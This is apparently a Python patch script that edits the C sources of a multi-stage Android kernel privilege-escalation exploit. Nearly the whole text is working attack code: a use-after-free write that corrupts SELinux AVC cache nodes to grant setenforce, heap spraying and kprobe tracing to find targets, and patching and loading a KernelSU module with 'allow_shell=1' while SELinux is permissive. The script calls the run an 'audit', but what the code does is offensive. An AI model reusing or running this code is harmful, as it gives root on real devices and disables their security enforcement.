                   "hybrid=%d\n", round + 1, avc_mode_name(cur_mode),
                   active_n, cur_delay, hybrid);
            if (cur_mode == 0) {
                int ci = active_n - 1 - (round % active_n);
                int tries = (avc_tries > 0)
                    ? (int)avc_tries : (hybrid ? 1 : 4);

                for (int t = 0; t < tries && !avc_ok; t++) {
                    if (avc_candidate_guard(active[ci], "patch") != 0 ||
                        avc_direct_uaf_write(active[ci] + 28, spray_n,
                                             spread_ms) < 0) {
                        fprintf(stderr, "[-] avc: guarded UAF write failed\n");
                        wfail = 1;
                        break;
                    }
                    patched[ci] = 1;
                    printf("[avc] patch OK node=%#llx off=0x1c mode=%s "
                           "try=%d\n", (unsigned long long)active[ci],
                           avc_mode_name(cur_mode), t + 1);
                    spray_drain();
                    sleep_ms_exact(cur_delay);
                    if (write(go, "R", 1) != 1 ||
                        read_full(st, &enf, sizeof(enf)) != 0) {
                        fprintf(stderr, "[-] avc: R trigger/response failed\n");
                        break;
                    }
                    if (tries > 1) {
                        printf("[timing] avc round=%d mode=%s delay=%d "
                               "elapsed=%ldms try=%d enf=%u cand=%d\n",
                               round + 1, avc_mode_name(cur_mode), cur_delay,
                               now_ms() - g_uaf_trigger_ts_ms, t + 1, enf, ci);
                        printf("[*] avc: newest-cand[%d] try %d enforce=%u\n",
                               ci, t + 1, enf);
                    } else {
                        printf("[timing] avc round=%d mode=%s delay=%d "
                               "elapsed=%ldms enf=%u cand=%d\n",
                               round + 1, avc_mode_name(cur_mode), cur_delay,
                               now_ms() - g_uaf_trigger_ts_ms, enf, ci);
                        printf("[*] avc: newest-cand[%d] enforce=%u\n",
                               ci, enf);
                    }
                    if (enf == 0)
                        avc_ok = 1;
                }
            } else if (cur_mode == 1) {
                for (int ci = 0; ci < active_n; ci++) {
                    if (avc_candidate_guard(active[ci], "patch") != 0 ||
                        avc_direct_uaf_write(active[ci] + 28, spray_n,
                                             spread_ms) < 0) {
                        fprintf(stderr, "[-] avc: guarded UAF write failed\n");
                        wfail = 1;
                        break;
                    }
                    patched[ci] = 1;
                    printf("[avc] patch OK node=%#llx off=0x1c mode=allcand\n",
                           (unsigned long long)active[ci]);
                    spray_drain();
                }
                if (!wfail) {
                    sleep_ms_exact(cur_delay);
                    if (write(go, "R", 1) != 1 ||
                        read_full(st, &enf, sizeof(enf)) != 0) {
                        fprintf(stderr, "[-] avc: R trigger/response failed\n");
                    } else {
                        printf("[timing] avc round=%d mode=%s delay=%d "
                               "elapsed=%ldms try=1 enf=%u\n",
                               round + 1, avc_mode_name(cur_mode), cur_delay,
                               now_ms() - g_uaf_trigger_ts_ms, enf);
                        printf("[*] avc: allcand(%d) sweep enforce=%u\n",
                               active_n, enf);
                        if (enf == 0)
                            avc_ok = 1;
                    }
                }
            } else if (cur_mode == 2) {
                int tries = (avc_tries > 0)
                    ? (int)avc_tries : (hybrid ? 1 : 2);
                int ci0 = active_n - 1;

                for (int k = 0; k < active_n && !avc_ok && !wfail; k++) {
                    int ci = (ci0 - k + active_n) % active_n;

                    for (int t = 0; t < tries && !avc_ok; t++) {
                        if (avc_candidate_guard(active[ci], "patch") != 0 ||
                            avc_direct_uaf_write(active[ci] + 28, spray_n,
                                                 spread_ms) < 0) {
                            fprintf(stderr,
                                    "[-] avc: guarded UAF write failed\n");
                            wfail = 1;
                            break;
                        }
                        patched[ci] = 1;
                        printf("[avc] patch OK node=%#llx off=0x1c "
                               "mode=percan try=%d\n",
                               (unsigned long long)active[ci], t + 1);
                        spray_drain();
                        sleep_ms_exact(cur_delay);
                        if (write(go, "R", 1) != 1 ||
                            read_full(st, &enf, sizeof(enf)) != 0) {
                            fprintf(stderr,
                                    "[-] avc: R trigger/response failed\n");
                            break;
                        }
                        if (tries > 1) {
                            printf("[timing] avc round=%d mode=%s delay=%d "
                                   "elapsed=%ldms try=%d enf=%u cand=%d\n",
                                   round + 1, avc_mode_name(cur_mode),
                                   cur_delay,
                                   now_ms() - g_uaf_trigger_ts_ms,
                                   t + 1, enf, ci);
                            printf("[*] avc: percan[%d] try %d enforce=%u\n",
                                   ci, t + 1, enf);
                        } else {
                            printf("[timing] avc round=%d mode=%s delay=%d "
                                   "elapsed=%ldms enf=%u cand=%d\n",
                                   round + 1, avc_mode_name(cur_mode),
                                   cur_delay,
                                   now_ms() - g_uaf_trigger_ts_ms, enf, ci);
                            printf("[*] avc: percan[%d] enforce=%u\n",
                                   ci, enf);
                        }
                        if (enf == 0)
                            avc_ok = 1;
                    }
                }
            } else {
                int ci = 0;

                if (avc_candidate_guard(active[ci], "patch") != 0 ||
                    avc_direct_uaf_write(active[ci] + 28, spray_n,
                                         spread_ms) < 0) {
                    fprintf(stderr, "[-] avc: guarded UAF write failed\n");
                    wfail = 1;
                } else {
                    patched[ci] = 1;
                    printf("[avc] patch OK node=%#llx off=0x1c mode=classic\n",
                           (unsigned long long)active[ci]);
                    spray_drain();
                    sleep_ms_exact(cur_delay);
                    if (write(go, "R", 1) != 1 ||
                        read_full(st, &enf, sizeof(enf)) != 0) {
                        fprintf(stderr, "[-] avc: R trigger/response failed\n");
                    } else {
                        printf("[timing] avc round=%d mode=%s delay=%d "
                               "elapsed=%ldms try=1 enf=%u cand=%d\n",
                               round + 1, avc_mode_name(cur_mode), cur_delay,
                               now_ms() - g_uaf_trigger_ts_ms, enf, ci);
                        printf("[*] avc: classic[%d] enforce=%u\n", ci, enf);
                        if (enf == 0)
                            avc_ok = 1;
                    }
                }
            }
            if (avc_ok)
                break;
            {
                int inv_ok = 0, inv_need = 0, inv_fail = 0;
                int inv_patched = 0;

                for (int k = 0; k < active_n; k++)
                    if (patched[k])
                        inv_patched++;
                /* In hybrid mode every candidate from the failed round must
                 * leave the AVC cache, including one whose flag store never
                 * landed (for example a pre-trigger reclaim failure).
                 * Otherwise the next B trigger hits the cached denied
                 * decision and cannot yield a fresh avc_node for round 2. */
                for (int k = 0; k < active_n; k++)
                    if (hybrid || patched[k])
                        inv_need++;
                printf("[avc] round=%d failed; rollback patched=%d "
                       "candidates=%d\n", round + 1, inv_patched, inv_need);
                for (int k = 0; k < active_n; k++) {
                    if (!(hybrid || patched[k]))
                        continue;
                    if (avc_candidate_guard(active[k], "invalidate") != 0 ||
                        avc_direct_uaf_write_syn(active[k], spray_n,
                                                 spread_ms) < 0) {
                        fprintf(stderr, "[-] avc: candidate key invalidate "
                                "failed node=%#llx; continuing rollback\n",
                                (unsigned long long)active[k]);
                        inv_fail = 1;
                        continue;
                    }
                    spray_drain();
                    inv_ok++;
                    printf("[avc] invalidated node=%#llx key fields\n",
                           (unsigned long long)active[k]);
                }
                printf("[avc] rollback invalidated %d/%d node(s)\n",
                       inv_ok, inv_need);
                if (inv_fail || (wfail && !hybrid)) {
                    avc_fatal = 1;
                    break;
                }
                if (wfail)
                    printf("[*] avc: hybrid round failed; continuing to "
                           "next scheduled round\n");
            }
        }
    }
    printf("[timing] avc total=%ldms rounds=%d result=%s\n",
           now_ms() - avc_t0_ms, avc_rounds_done,
           avc_ok ? "ok" : "fail");
    if (!avc_ok) {
        fprintf(stderr, "[-] stage 7/9 FAILED: setenforce grant failed\n");
        stop_child_and_restore(child, go, "AVC setenforce grant failed");
        return 1;
    }
    printf("[+] stage 7/9 done: shell setenforce granted\n");
'''
    e = _hslice(e, "    int avc_ok = 0;\n    long avc_t0_ms = now_ms();",
                "\n    /* 8. Release the child:", _new_avc, "avc parent block")

    # Release stage: create go.flag before X and never SIGKILL the child.
    _new_release = r'''    printf("[*] === stage 8/9: release child ===\n");
    {
        int gg = open("/data/local/tmp/go.flag",
                      O_CREAT | O_EXCL | O_WRONLY | O_NOFOLLOW | O_CLOEXEC,
                      0644);
        int gerr = 0;

        if (gg < 0)
            gerr = errno;
        else {
            if (write(gg, "1", 1) != 1)
                gerr = errno ? errno : EIO;
            if (close(gg) != 0 && gerr == 0)
                gerr = errno;
        }
        if (gerr) {
            fprintf(stderr, "[-] cannot create go.flag errno=%d\n", gerr);
            stop_child_and_restore(child, go, "go.flag create failed");
            return 1;
        }
    }
    printf("[+] stage 8/9a done: go.flag written\n");
    if (write(go, "X", 1) != 1) {
        fprintf(stderr, "[-] cannot release child errno=%d\n", errno);
        stop_child_and_restore(child, go, "child release write failed");
        return 1;
    }
    printf("[+] stage 8/9 done: child released\n");
'''
    e = _hslice(e, '    printf("[*] releasing child (flag-gated)\\n");',
                "\n    /* 9. Wait (bounded) for the child's final shell proof",
                _new_release, "stage8 release")

    e = _hr(e,
        "    /* 9. Wait (bounded) for the child's final shell proof to land.",
        '    printf("[*] === stage 9/9: wait for child final proof ===\\n");\n'
        "    /* 9. Wait (bounded) for the child's final shell proof to land.",
        "stage9 start")
    e = _hr(e,
        "    spray_release();\n    if (final_stage_ok)",
        '    spray_release();\n'
        '    parent_try_restore_enforcing("final");\n'
        '    {\n'
        '        int enf_final = selinux_enforce_now();\n\n'
        '        if (enf_final != 1) {\n'
        '            fprintf(stderr, "[-] final enforce=%d != 1; failing run\\n",\n'
        '                    enf_final);\n'
        '            final_stage_ok = 0;\n'
        '        }\n'
        '    }\n'
        '    printf("[*] === audit complete: final_stage_ok=%d enforce=%d ===\\n",\n'
        '           final_stage_ok, selinux_enforce_now());\n'
        "    if (final_stage_ok)",
        "final restore/log")

    # AVC helpers: canonical/aligned pointer gate, fresh trace revalidation.
    e = _hr(e,
'''#define AVC_MAX_CAND 8

static int trace_avc_ptrs(''',
'''#define AVC_MAX_CAND 8

static int avc_node_ptr_valid(unsigned long long p) {
    return p && (p >> 48) == 0xffffULL && (p & 7ULL) == 0;
}

static int trace_avc_ptrs(''', "avc ptr helper")
    e = _hr(e,
        "                    if ((site & 0x1fffff) == AVC_SITE_LOW21 && ptr) {",
        "                    if ((site & 0x1fffff) == AVC_SITE_LOW21 &&\n"
        "                        avc_node_ptr_valid(ptr)) {",
        "trace_avc_ptrs validation")
    e = _hr(e,
        "            if (avc_line_u64(line, \"node=\", &v) != 0 || !v) {",
        "            if (avc_line_u64(line, \"node=\", &v) != 0 ||\n"
        "                !avc_node_ptr_valid(v)) {",
        "text node validation")
    e = _hr(e,
'''                    if (!dup && nout < max)
                        out[nout++] = node;
                    break;''',
'''                    if (!dup) {
                        if (nout == max) {
                            memmove(out, out + 1,
                                    (size_t)(max - 1) * sizeof(out[0]));
                            nout--;
                        }
                        out[nout++] = node;
                    }
                    break;''', "avc newest retention")

    # Cleanup reports failures; setup failure logs cleanup failures too.
    _cleanup_old = '''static void avc_probes_cleanup(void) {
    (void)avc_trace_write(TR_PATH "/events/irq/enable", "0\\n", 0);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcins\\n", 1);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcnod\\n", 1);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcden\\n", 1);
}
'''
    _cleanup_new = r'''static int avc_probes_cleanup(void) {
    int rc = 0;

    if (avc_trace_write(TR_PATH "/events/irq/enable", "0\n", 0) != 0) {
        fprintf(stderr, "[-] avc: cleanup irq disable failed errno=%d\n",
                errno);
        rc = -1;
    }
    if (avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcins\n", 1) != 0) {
        fprintf(stderr, "[-] avc: cleanup davcins failed errno=%d\n", errno);
        rc = -1;
    }
    if (avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcnod\n", 1) != 0) {
        fprintf(stderr, "[-] avc: cleanup davcnod failed errno=%d\n", errno);
        rc = -1;
    }
    if (avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcden\n", 1) != 0) {
        fprintf(stderr, "[-] avc: cleanup davcden failed errno=%d\n", errno);
        rc = -1;
    }
    return rc;
}
'''
    e = _hr(e, _cleanup_old, _cleanup_new, "cleanup return")

    _guard_old = "static int direct_uaf_write_ex(unsigned long long target, long spray_n,\n"
    _guard_anchor = "static int avc_filter_raw_nodes(const unsigned long long *raw, int nraw,"
    # Insert node liveness guard after avc_filter_raw_nodes returns.
    _guard_insert = r'''
static uint64_t g_avc_proof_nodes[32];
static int g_avc_proof_n;

static void avc_proof_reset(const char *why) {
    g_avc_proof_n = 0;
    printf("[avc] proof reset (%s): round-scoped /trace evidence cleared\n",
           why);
}

static int avc_candidate_proven(uint64_t node) {
    if (!avc_node_ptr_valid(node))
        return 0;
    for (int k = 0; k < g_avc_proof_n; k++)
        if (g_avc_proof_nodes[k] == node)
            return 1;
    return 0;
}

static int avc_proof_set(const uint64_t *nodes, int nnodes,
                         const char *where) {
    int n = 0;

    g_avc_proof_n = 0;
    for (int i = 0; i < nnodes; i++) {
        uint64_t v = nodes[i];
        int dup = 0;

        if (!avc_node_ptr_valid(v))
            continue;
        for (int k = 0; k < n; k++)
            if (g_avc_proof_nodes[k] == v) {
                dup = 1;
                break;
            }
        if (dup)
            continue;
        if (n < (int)(sizeof(g_avc_proof_nodes) /
                      sizeof(g_avc_proof_nodes[0])))
            g_avc_proof_nodes[n++] = v;
    }
    g_avc_proof_n = n;
    /* The child already cross-checked these nodes against this round's
     * fresh /trace text davcnod events and the raw per-CPU ring before
     * replying.  The parent keeps only that round-scoped proof because
     * the child's raw read consumed the ring and each write helper resets
     * it again; re-reading /trace after the first write cannot work. */
    printf("[avc] proof (%s): captured %d fresh validated node(s) from "
           "this round's /trace\n", where, n);
    for (int k = 0; k < n; k++)
        printf("[avc] proof node[%d]=%#llx\n", k,
               (unsigned long long)g_avc_proof_nodes[k]);
    return n;
}

static int avc_candidate_guard(unsigned long long node, const char *where) {
    if (!avc_node_ptr_valid(node)) {
        fprintf(stderr, "[-] avc guard (%s): invalid pointer %#llx\n",
                where, node);
        return -1;
    }
    if (!avc_candidate_proven(node)) {
        fprintf(stderr, "[-] avc guard (%s): node=%#llx absent from current "
                "round's fresh trace proof (%d nodes); refusing write\n",
                where, node, g_avc_proof_n);
        return -1;
    }
    printf("[avc] guard (%s): node=%#llx canonical=1 aligned=1 "
           "fresh_round_proof=1\n", where, node);
    return 0;
}

'''
    # Must insert after avc_filter_raw_nodes function, before direct_uaf_write_ex.
    e = _hr(e, _guard_old, _guard_insert + _guard_old,
            "avc guard insert")

    # Every direct UAF store now uses the trace-verified reclaim path.
    e = _hslice(e, _guard_old,
                "static int direct_uaf_write(unsigned long long target, long spray_n,",
                r'''static int direct_uaf_write_verified_ex(unsigned long long target,
                                        long spray_n, long spread_ms,
                                        int syn_zero);

static int direct_uaf_write_ex(unsigned long long target, long spray_n,
                               long spread_ms, int syn_zero) {
    /* All callers share the trace-verified reclaim path; a failed reclaim
     * returns before the pad report is ever issued. */
    return direct_uaf_write_verified_ex(target, spray_n, spread_ms, syn_zero);
}

''', "unify direct uaf")
    e = _hr(e,
        "static int avc_direct_uaf_write_verified_ex(unsigned long long target,",
        "static int direct_uaf_write_verified_ex(unsigned long long target,",
        "rename verified")
    e = _hr(e,
'''    int rc = -1;
    cpu_set_t saved_aff;
    int pinned = 0, trace_active = 0, trace_fd = -1;
    unsigned long long touch_ptr = 0;
    unsigned long long touch_cands[3];
    int touch_cpu = -1, touch_count = 0, touch_ambig = 0;

    if (!spray_buf)''',
'''    int rc = -1;
    cpu_set_t saved_aff;
    int pinned = 0, trace_active = 0, trace_fd = -1;
    unsigned long long touch_ptr = 0;
    unsigned long long touch_cands[3];
    int touch_cpu = -1, touch_count = 0, touch_ambig = 0;

    printf("[uaf] write begin target=%#llx mode=%s spray=%ld spread=%ldms\\n",
           target, syn_zero ? "zero" : "switch", spray_n, spread_ms);
    if (!spray_buf)''', "uaf begin log")
    e = _hr(e,
'''    free(tb);
    free(spray_buf);
    return rc;
}

static int avc_direct_uaf_write(unsigned long long target, long spray_n,''',
'''    free(tb);
    free(spray_buf);
    if (rc == 0)
        printf("[uaf] write OK target=%#llx mode=%s\\n", target,
               syn_zero ? "zero" : "switch");
    else
        fprintf(stderr, "[-] uaf: write FAILED target=%#llx mode=%s "
                "(no trigger issued unless reclaim was proven)\\n",
                target, syn_zero ? "zero" : "switch");
    return rc;
}

static int avc_direct_uaf_write(unsigned long long target, long spray_n,''',
        "uaf end log")
    e = _hr(e,
'''static int avc_direct_uaf_write(unsigned long long target, long spray_n,
                                long spread_ms) {
    return avc_direct_uaf_write_verified_ex(target, spray_n, spread_ms, 0);
}''',
'''static int avc_direct_uaf_write(unsigned long long target, long spray_n,
                                long spread_ms) {
    return direct_uaf_write_verified_ex(target, spray_n, spread_ms, 0);
}''', "avc write wrapper")
    e = _hr(e,
'''static int avc_direct_uaf_write_syn(unsigned long long target, long spray_n,
                                    long spread_ms) {
    return avc_direct_uaf_write_verified_ex(target, spray_n, spread_ms, 1);
}''',
'''static int avc_direct_uaf_write_syn(unsigned long long target, long spray_n,
                                    long spread_ms) {
    return direct_uaf_write_verified_ex(target, spray_n, spread_ms, 1);
}''', "avc syn wrapper")

    # Child: cleanup failure invalidates the probe result; post_enf != 1 is
    # not a verified candidate.
    e = _hr(e,
'''            if (probes_ready) {
                avc_probes_cleanup();
                probes_ready = 0;
            }''',
'''            if (probes_ready) {
                if (avc_probes_cleanup() != 0) {
                    fprintf(stderr, "[!] avc: probe cleanup failed; "
                            "refusing candidate result\\n");
                    probe_ok = 0;
                }
                probes_ready = 0;
            }''', "b_report cleanup")
    e = _hr(e,
'''                } else if (post_enf == 1) {
                    unsigned long long raw[AVC_MAX_CAND];
                    int nr = trace_avc_ptrs(tb, (size_t)tn, (int)getpid(),
                                            raw, AVC_MAX_CAND);

                    ncand = avc_filter_raw_nodes(raw, nr, vnode, nv,
                                                 cand, AVC_MAX_CAND);
                    probe_ok = 1;
                } else {
                    probe_ok = 1;
                }''',
'''                } else if (post_enf == 1) {
                    unsigned long long raw[AVC_MAX_CAND];
                    int nr = trace_avc_ptrs(tb, (size_t)tn, (int)getpid(),
                                            raw, AVC_MAX_CAND);

                    ncand = avc_filter_raw_nodes(raw, nr, vnode, nv,
                                                 cand, AVC_MAX_CAND);
                    probe_ok = 1;
                } else {
                    fprintf(stderr, "[!] avc: post enforce=%d != 1; "
                            "no candidate accepted\\n", post_enf);
                    probe_ok = 0;
                }''', "child probe fail closed")

    open(ep, "w").write(e)

    # --- ko_patch.c: MISSING gate + exclusive temp file -------------------
    kp2 = os.path.join(DST, "ko_patch.c")
    k = open(kp2).read()
    k = _hr(k, "#include <unistd.h>\n", "#include <unistd.h>\n#include <sys/stat.h>\n",
            "ko_patch stat include")
    k = _hr(k,
'''    if (argc != 6) {
        fprintf(stderr, "usage: %s <in.ko> <out.ko> <syms.txt> <slide_hex> <vermagic>\\n", argv[0]);
        return 2;
    }
    data = read_all(argv[1], &len);''',
'''    if (argc != 6) {
        fprintf(stderr, "usage: %s <in.ko> <out.ko> <syms.txt> <slide_hex> <vermagic>\\n", argv[0]);
        return 2;
    }
    /* Never leave a stale output that a later loader could mistake for this
     * boot's patched module.  Failure paths must leave no output at all. */
    if (unlink(argv[2]) != 0 && errno != ENOENT) {
        printf("ERR=unlink_old:%d\\n", errno);
        return 1;
    }
    printf("[ko_patch] start in=%s out=%s syms=%s slide=%s release=%s\\n",
           argv[1], argv[2], argv[3], argv[4], argv[5]);
    data = read_all(argv[1], &len);''', "ko_patch start")
    k = _hr(k,
'''    /* 先写临时文件，全部成功后才 rename，失败时不发布半成品。 */
    tmp_len = strlen(argv[2]) + 32;
    tmp = malloc(tmp_len);
    if (!tmp) {
        printf("ERR=write:%d\\n", ENOMEM);
        free(data);
        return 1;
    }
    snprintf(tmp, tmp_len, "%s.tmp.%ld", argv[2], (long)getpid());
    out = fopen(tmp, "wb");
    if (!out) {
        int e = errno;

        printf("ERR=write:%d\\n", e);
        free(tmp);
        free(data);
        return 1;
    }
    put = fwrite(data, 1, len, out);
    if (put != len)
        werr = EIO;
    if (fclose(out) != 0 && werr == 0)
        werr = errno;
    if (werr != 0) {
        unlink(tmp);
        printf("ERR=write:%d\\n", werr);
        free(tmp);
        free(data);
        return 1;
    }
    if (rename(tmp, argv[2]) != 0) {
        int e = errno;

        unlink(tmp);
        printf("ERR=write:%d\\n", e);
        free(tmp);
        free(data);
        return 1;
    }
    free(tmp);
    free(data);
    printf("PATCHED=%d MISSING=%d VERMAGIC=%s\\n", patched, missing, vermagic);
    return 0;''',
'''    if (missing > 0) {
        printf("ERR=missing_symbols:%d PATCHED=%d MISSING=%d\\n",
               missing, patched, missing);
        free(data);
        return 1;
    }
    /* Write to a private fd with O_EXCL|O_NOFOLLOW, fsync, fchmod on the
     * fd, then publish atomically.  No predictable tempfile reuse or
     * symlink following in the shared /data/local/tmp directory. */
    tmp_len = strlen(argv[2]) + 48;
    tmp = malloc(tmp_len);
    if (!tmp) {
        printf("ERR=write:%d\\n", ENOMEM);
        free(data);
        return 1;
    }
    snprintf(tmp, tmp_len, "%s.tmp.%ld", argv[2], (long)getpid());
    (void)unlink(tmp);
    {
        int tfd = open(tmp, O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW |
                          O_CLOEXEC, 0600);

        if (tfd < 0) {
            int e = errno;

            printf("ERR=write:%d\\n", e);
            free(tmp);
            free(data);
            return 1;
        }
        out = fdopen(tfd, "wb");
        if (!out) {
            int e = errno;

            close(tfd);
            unlink(tmp);
            printf("ERR=write:%d\\n", e);
            free(tmp);
            free(data);
            return 1;
        }
    }
    put = fwrite(data, 1, len, out);
    if (put != len)
        werr = EIO;
    if (werr == 0 && fchmod(fileno(out), 0644) != 0)
        werr = errno;
    if (werr == 0 && fsync(fileno(out)) != 0)
        werr = errno;
    if (fclose(out) != 0 && werr == 0)
        werr = errno;
    if (werr != 0) {
        unlink(tmp);
        printf("ERR=write:%d\\n", werr);
        free(tmp);
        free(data);
        return 1;
    }
    if (rename(tmp, argv[2]) != 0) {
        int e = errno;

        unlink(tmp);
        printf("ERR=write:%d\\n", e);
        free(tmp);
        free(data);
        return 1;
    }
    free(tmp);
    free(data);
    printf("PATCHED=%d MISSING=%d VERMAGIC=%s\\n", patched, missing, vermagic);
    return missing > 0 ? 1 : 0;''', "ko_patch temp/missing")
    open(kp2, "w").write(k)

    # --- ksu_boot.c: regular-file/no-follow copy, prep gate, load logs ----
    kp = os.path.join(DST, "ksu_boot.c")
    kb = open(kp).read()
    kb = _hr(kb,
'''static int copy_file(const char *src, const char *dst, mode_t mode)
{
    char buf[65536];
    int in = open(src, O_RDONLY);
    int out;
    ssize_t n;

    if (in < 0)
        return -1;
    out = open(dst, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (out < 0) {
        close(in);
        return -1;
    }
    while ((n = read(in, buf, sizeof buf)) > 0) {
        char *p = buf;

        while (n > 0) {
            ssize_t w = write(out, p, (size_t)n);

            if (w <= 0) {
                close(in);
                close(out);
                return -1;
            }
            p += w;
            n -= w;
        }
    }
    close(in);
    close(out);
    if (n < 0)
        return -1;
    (void)chmod(dst, mode);
    return 0;
}''',
'''static int copy_file(const char *src, const char *dst, mode_t mode)
{
    char buf[65536], tmp[700];
    struct stat st;
    int in = -1, out = -1, werr = 0, tl;
    ssize_t n;

    tl = snprintf(tmp, sizeof tmp, "%s.tmp.%ld", dst, (long)getpid());
    if (tl < 0 || (size_t)tl >= sizeof tmp)
        return -1;
    in = open(src, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (in < 0) {
        printf("[-] ksu: copy %s open failed errno=%d\\n", src, errno);
        return -1;
    }
    if (fstat(in, &st) != 0 || !S_ISREG(st.st_mode) || st.st_size <= 0) {
        printf("[-] ksu: copy %s is not a non-empty regular file\\n", src);
        close(in);
        return -1;
    }
    (void)unlink(tmp);
    out = open(tmp, O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW | O_CLOEXEC,
               0600);
    if (out < 0) {
        printf("[-] ksu: copy temp %s open failed errno=%d\\n", tmp, errno);
        close(in);
        return -1;
    }
    while ((n = read(in, buf, sizeof buf)) > 0) {
        char *p = buf;

        while (n > 0) {
            ssize_t w = write(out, p, (size_t)n);

            if (w <= 0) {
                werr = errno ? errno : EIO;
                break;
            }
            p += w;
            n -= w;
        }
        if (werr)
            break;
    }
    if (n < 0 && !werr)
        werr = errno;
    if (!werr && fsync(out) != 0)
        werr = errno;
    if (!werr && fchmod(out, mode) != 0)
        werr = errno;
    if (close(in) != 0 && !werr)
        werr = errno;
    in = -1;
    if (close(out) != 0 && !werr)
        werr = errno;
    out = -1;
    if (!werr && rename(tmp, dst) != 0)
        werr = errno;
    if (werr) {
        if (in >= 0)
            close(in);
        if (out >= 0)
            close(out);
        (void)unlink(tmp);
        printf("[-] ksu: copy %s -> %s failed errno=%d\\n", src, dst, werr);
        return -1;
    }
    printf("[ksu] copy OK %s -> %s mode=%o size=%lld\\n", src, dst,
           (unsigned)mode, (long long)st.st_size);
    return 0;
}''', "copy_file")
    kb = _hr(kb,
'''static long file_size(const char *path)
{
    struct stat st;

    return stat(path, &st) == 0 ? (long)st.st_size : -1;
}''',
'''static long file_size(const char *path)
{
    struct stat st;

    /* lstat + S_ISREG: reject symlinks and non-regular files everywhere,
     * including /data/local/tmp inputs and the patched module. */
    if (lstat(path, &st) != 0 || !S_ISREG(st.st_mode))
        return -1;
    return (long)st.st_size;
}''', "file_size lstat")
    kb = _hr(kb,
'''/* Patch the module for this boot's slide into /data/local/tmp without
 * loading it.  Used by the AVC endgame: the loader's fsuid is zeroed
 * later, so it can no longer create the temporary file in that
 * directory; it only re-opens the finished file. */
int ksu_preprepare_module(unsigned long long slide, const char *syms_path)
{
    char ko[256], rel[128] = "", sslide[32];
    char *av[7];

    if (!syms_path || !*syms_path)
        syms_path = KSU_SYMS_DEFAULT;
    if (file_size(KSU_KO_DEFAULT) > 0) {
        snprintf(ko, sizeof ko, "%s", KSU_KO_DEFAULT);
    } else if (extract_module(ko, sizeof ko) != 0) {
        return -1;
    }
    kernel_release(rel, sizeof rel);
    snprintf(sslide, sizeof sslide, "%#llx", slide);
    av[0] = (char *)"ko_patch";
    av[1] = ko;
    av[2] = (char *)KSU_KO_PATCHED;
    av[3] = (char *)syms_path;
    av[4] = sslide;
    av[5] = rel;
    av[6] = NULL;
    printf("[ksu] preprepare ko_patch slide=%s release=%s\\n", sslide, rel);
    if (ko_patch_cli(6, av) != 0 || file_size(KSU_KO_PATCHED) <= 0) {
        printf("[-] ksu: preprepare patch failed\\n");
        return -1;
    }
    return 0;
}''',
'''/* Patch the module for this boot's slide into /data/local/tmp without
 * loading it.  Any failure removes the output so a stale module can never
 * be consumed later inside the Permissive window. */
int ksu_preprepare_module(unsigned long long slide, const char *syms_path)
{
    char ko[256], rel[128] = "", sslide[32];
    char *av[7];

    printf("[ksu] preprepare: begin slide=%#llx syms=%s\\n", slide,
           syms_path && *syms_path ? syms_path : KSU_SYMS_DEFAULT);
    if (!syms_path || !*syms_path)
        syms_path = KSU_SYMS_DEFAULT;
    if (file_size(KSU_KO_DEFAULT) > 0) {
        snprintf(ko, sizeof ko, "%s", KSU_KO_DEFAULT);
    } else if (extract_module(ko, sizeof ko) != 0) {
        printf("[-] ksu: preprepare: no usable module source\\n");
        (void)unlink(KSU_KO_PATCHED);
        return -1;
    }
    printf("[ksu] preprepare: source=%s size=%ld\\n", ko, file_size(ko));
    if (unlink(KSU_KO_PATCHED) != 0 && errno != ENOENT) {
        printf("[-] ksu: preprepare: cannot remove stale %s errno=%d\\n",
               KSU_KO_PATCHED, errno);
        return -1;
    }
    kernel_release(rel, sizeof rel);
    snprintf(sslide, sizeof sslide, "%#llx", slide);
    av[0] = (char *)"ko_patch";
    av[1] = ko;
    av[2] = (char *)KSU_KO_PATCHED;
    av[3] = (char *)syms_path;
    av[4] = sslide;
    av[5] = rel;
    av[6] = NULL;
    printf("[ksu] preprepare: ko_patch slide=%s release=%s\\n", sslide, rel);
    if (ko_patch_cli(6, av) != 0 || file_size(KSU_KO_PATCHED) <= 0) {
        printf("[-] ksu: preprepare patch failed (MISSING or patch error); "
               "output removed\\n");
        (void)unlink(KSU_KO_PATCHED);
        return -1;
    }
    printf("[+] ksu: preprepare OK out=%s size=%ld\\n", KSU_KO_PATCHED,
           file_size(KSU_KO_PATCHED));
    return 0;
}''', "preprepare")
    kb = _hr(kb,
'''static int write_text_file(const char *path, const char *s)
{
    int f = open(path, O_WRONLY);
    ssize_t n;

    if (f < 0)
        return -1;
    n = write(f, s, strlen(s));
    close(f);
    return n == (ssize_t)strlen(s) ? 0 : -1;
}''',
'''static int write_text_file(const char *path, const char *s)
{
    int f = open(path, O_WRONLY | O_NOFOLLOW | O_CLOEXEC);
    ssize_t n;

    if (f < 0)
        return -1;
    n = write(f, s, strlen(s));
    if (close(f) != 0 && n == (ssize_t)strlen(s))
        return -1;
    return n == (ssize_t)strlen(s) ? 0 : -1;
}''', "write_text_file")
    kb = _hr(kb,
'''/* finit_module the module the parent patched for this boot. */
static int ksu_load_module(void)
{
    int fd;

    if (file_size(KSU_KO_PATCHED) <= 0) {
        printf("[-] ksu: %s missing\\n", KSU_KO_PATCHED);
        return -1;
    }
    /* The parent patched the module while its fsuid still owned
     * /data/local/tmp; this process runs with fsuid 0 and cannot create
     * the temporary file there.  The permissive window is already open,
     * so the ksu_file label is not needed. */
    printf("[ksu] permissive: skipping ksu_file label\\n");
    ksu_sync();
    fd = open(KSU_KO_PATCHED, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    errno = 0;
    {
        long rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
        int fe = errno;
        int enf_err;

        close(fd);
        /* Close the window immediately, before any logging or
         * userspace work. */
        enf_err = restore_enforcing("finit_module");
        printf("[ksu] finit_module=%ld errno=%d enforce=%d\\n", rc, fe,
               read_int_file("/sys/fs/selinux/enforce"));
        ksu_sync();
        if (rc != 0 || enf_err != 0)
            return -1;
    }
    return 0;
}''',
'''/* finit_module the module the parent patched for this boot. */
